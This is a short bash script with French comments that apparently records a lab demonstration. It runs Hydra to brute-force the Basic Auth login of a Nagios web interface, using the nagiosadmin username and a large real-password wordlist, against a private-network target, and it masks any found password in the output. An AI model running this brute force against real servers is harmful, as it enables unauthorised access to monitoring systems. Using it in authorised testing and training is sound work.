#!/usr/bin/env bash
# Capture 03 — brute force Basic Auth sur /nagios/ (exécution réelle, mot de passe masqué).
# Prérequis : WORDLIST pointe vers Top12Thousand-probable-v2.txt.
set -euo pipefail
TARGET="${TARGET:-192.168.99.12}"
WORDLIST="${WORDLIST:-/home/test/Documents/PROJETS/wordlists/probable-wordlists/Real-Passwords/Top12Thousand-probable-v2.txt}"
printf '\033[H\033[2J'
echo "=== 21-18 · 03 — Hydra http-get sur /nagios/ (Basic Auth) ==="
echo "\$ hydra -l nagiosadmin -P Top12Thousand-probable-v2.txt -t 4 -f http-get://${TARGET}/nagios/"
hydra -l nagiosadmin -P "${WORDLIST}" -t 4 -f -I "http-get://${TARGET}/nagios/" 2>&1 \
  | sed -E 's/(password: ).*/\1<masqué>/' | tail -n 11
